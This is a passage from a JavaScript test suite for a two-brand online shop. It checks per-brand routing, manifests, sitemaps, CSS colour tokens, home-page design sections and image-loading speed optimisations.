    /data-themes="lemon,charcoal,offwhite"/.test(nuktoShell) && /data-default-theme="lemon"/.test(nuktoShell));
  t("shells: canonical/og/manifest/icon are per brand",
    /rel="canonical" href="https:\/\/maneshkumarcommissionagent\.dpdns\.org\/"/.test(rawShell) &&
    /rel="canonical" href="https:\/\/nukto\.shop\/"/.test(nuktoShell) &&
    /href="manifest-mkca\.webmanifest"/.test(rawShell) && /href="manifest-nukto\.webmanifest"/.test(nuktoShell) &&
    /href="logo-mkca\.svg"/.test(rawShell) && /href="logo-nukto\.svg"/.test(nuktoShell));

  const cfg = JSON.parse(srcFile("vercel.json"));
  const nuktoRw = cfg.rewrites.find(r => r.source === "/(.*)" && (r.has || []).some(h => h.type === "host" && /nukto/.test(h.value)));
  t("routing: a host-conditional rewrite sends nukto.shop to the nukto shell",
    !!nuktoRw && nuktoRw.destination === "/nukto.html", JSON.stringify(nuktoRw));
  t("routing: /robots.txt is served per brand (mkca default, nukto on its hosts)",
    cfg.rewrites.some(r => r.source === "/robots.txt" && r.destination === "/robots-mkca.txt" && !r.has) &&
    cfg.rewrites.some(r => r.source === "/robots.txt" && r.destination === "/robots-nukto.txt" && (r.has || []).length));
  t("routing: the /admin rewrites for the MKCA shell survived",
    cfg.rewrites.some(r => r.source === "/admin" && r.destination === "/index.html"));

  const manMk = JSON.parse(srcFile("manifest-mkca.webmanifest"));
  const manNk = JSON.parse(srcFile("manifest-nukto.webmanifest"));
  t("manifests: names, theme colours and icons are per brand",
    manMk.name === "Manesh Kumar Commission Agent" && manMk.theme_color === "#F6EFE6" &&
    manMk.icons[0].src === "logo-mkca.svg" &&
    manNk.name === "Nukto.Shop" && manNk.theme_color === "#DFFF00" && manNk.icons[0].src === "logo-nukto.svg");
  t("robots: each brand points crawlers at its own sitemap",
    /Sitemap: https:\/\/maneshkumarcommissionagent\.dpdns\.org\/sitemap\.xml/.test(srcFile("robots-mkca.txt")) &&
    /Sitemap: https:\/\/nukto\.shop\/sitemap-nukto\.xml/.test(srcFile("robots-nukto.txt")));
  t("sitemaps: the nukto sitemap lists nukto.shop URLs only",
    /<loc>https:\/\/nukto\.shop\/<\/loc>/.test(srcFile("sitemap-nukto.xml")) &&
    !/maneshkumarcommissionagent/.test(srcFile("sitemap-nukto.xml")));

  const tokens = f => [...srcFile(f).matchAll(/(--[a-z0-9-]+)\s*:/g)].map(m => m[1]).sort().join(",");
  t("tokens: brand-mkca.css and brand-lemon.css define the SAME variable names",
    tokens("brand-mkca.css") === tokens("brand-lemon.css"));
  t("tokens: the two brands share no signature colour",
    !/#DFFF00|#A78BFA/.test(srcFile("brand-mkca.css")) && !/#C1553B|#F6EFE6/.test(srcFile("brand-lemon.css")));
  t("tokens: styles.css itself is brand-agnostic (no hard-coded brand hexes)",
    !/#DFFF00|#C1553B|#A78BFA|#1E3A8A/i.test(srcFile("styles.css")));
}

/* ---------- U: Concept C design layer (MKCA) ---------- */
{
  const home = app.productsPage("", "", "");
  t("design: the MKCA home renders the auto full-screen product slider first",
    /class="hero-slider"/.test(home) && /hs-slide/.test(home) && /hs-title/.test(home));
  t("design: home redesign sections present (categories/sale1212/brands/banners/bags/shoes/deals)",
    /pop-cat/.test(home) && /sale1212/.test(home) && /12\.12/.test(home) &&
    /brand-chip/.test(home) && /brand-mono/.test(home) &&
    /disc-banner/.test(home) && /Bags Collection/.test(home) && /Shoes & Footwear/.test(home) && /Hot Deals/.test(home));
  t("design: discount banners use DIFFERENT percentages (not all the same)",
    /disc-pct">50%/.test(home) && /disc-pct">40%/.test(home) && /disc-pct">15%/.test(home));
  t("design: promo sale discounts exist with varied percentages",
    (() => { const s = new Set(app.PRODUCTS.filter(p=>!p.hidden).map(p=>app.discountPct(p)).filter(d=>d>0)); return s.size >= 4; })());
  t("design: New Year gift banner present", /New Year/.test(home) && /Gift Sale/.test(home));
  /* Speed (owner 2026-12-22: site stuck ho rahi thi, images ek dum se download
     mat karwao): home par har category ki rail dobara render nahi hoti (sirf
     bags/shoes/deals rails), slider ki pehli image pehle load hoti hai aur
     baqi slides tabhi download hoti hain jab slide aati hai (data-src). */
  t("speed: home renders only the few redesign rails (no all-category dump)",
    (home.match(/cat-rail/g) || []).length <= 5, (home.match(/cat-rail/g) || []).length);
  t("speed: slider first image is eager/high-priority, later slides deferred via data-src",
    /fetchpriority="high"/.test(home) && /data-src=/.test(home));
  t("speed: feed renders 24 cards first, rest on scroll", /FEED_STEP=24/.test(appSrc));
  t("speed: video cards use gallery photo thumb, video loads only on play",
    /const gp = \(p\.gal\|\|\[\]\)\.find\(g=>g && !isVideoUrl/.test(appSrc) && /preload="none"/.test(appSrc));
  t("speed: search index is lazy (boot does not build it)",
    !/buildPromoDiscounts\(\);\s*buildSearchIndex\(\);/.test(appSrc) && /_searchBuilt/.test(appSrc));
  t("loading: shop gradient background + nukto bag logo carries N",
    /#loading\{min-height:100vh/.test(srcFile("styles.css")) &&
    /M52\.5 85\.5V67\.8L67\.5 85\.5V67\.8/.test(fs.readFileSync(path.join(__dirname, "..", "img", "bag-nukto.svg"), "utf8")) &&
    !/M45\.4/.test(fs.readFileSync(path.join(__dirname, "..", "img", "bag-nukto.svg"), "utf8")));
  t("search: clean 'Results for' heading, no product count/number shown",
    (() => { const s = app.productsPage("cream", "", ""); return /Results for/.test(s) && !/exact match/.test(s); })());
  t("logo: nukto logo carries N (not MK) and tab icons exist on disk",
    (() => { const svg = fs.readFileSync(path.join(__dirname, "..", "logo-nukto.svg"), "utf8");
      return /25\.7 44\.2V33\.4l12\.6/.test(svg) && !/M24\.3/.test(svg) &&
        fs.existsSync(path.join(__dirname, "..", "favicon-32.png")) &&
        fs.existsSync(path.join(__dirname, "..", "logo-192.png")) &&
        fs.existsSync(path.join(__dirname, "..", "logo-512.png")); })());
  t("brands: famous tiles use real brand colours, store tiles use site primary",
    /#FF6900/.test(home) && /var\(--primary-d\)/.test(home));
  t("design: the hero photo exists on disk and is a real JPEG",
    (() => { const f = path.join(__dirname, "..", "img", "hero-mkca.jpg");
      return fs.existsSync(f) && fs.readFileSync(f).slice(0, 3).equals(Buffer.from([0xff, 0xd8, 0xff])); })());
  t("design: the nukto shell never references the MKCA hero photo",
    !/hero-mkca/.test(nuktoShell));
  t("design: ink header + split-hero rules live ONLY in brand-mkca.css",
    /header\.top\{background:#1B1B1B/.test(srcFile("brand-mkca.css")) &&
    /\.hero-split\{display:grid/.test(srcFile("brand-mkca.css")) &&
    !/hero-split/.test(srcFile("brand-lemon.css")) && !/hero-split/.test(srcFile("styles.css")));
  t("design: both og share cards exist and each shell points at its own",
    fs.existsSync(path.join(__dirname, "..", "og-cover-mkca.png")) &&
    fs.existsSync(path.join(__dirname, "..", "og-cover-nukto.png")) &&
    /og-cover-mkca\.png/.test(rawShell) && /og-cover-nukto\.png/.test(nuktoShell) &&
    !/og-cover-nukto/.test(rawShell) && !/og-cover-mkca/.test(nuktoShell));
  t("design: MKCA palette tokens match the approved Concept C mockup",
    /--bg:#F6EFE6/.test(srcFile("brand-mkca.css")) && /--lemon:#C1553B/.test(srcFile("brand-mkca.css")) &&
    /--lav:#B87333/.test(srcFile("brand-mkca.css")) && /--ink-strong:#1B1B1B/.test(srcFile("brand-mkca.css")));
}

console.log(`\n${pass} passed, ${fail} failed`);
process.exit(fail ? 1 : 0);
})();
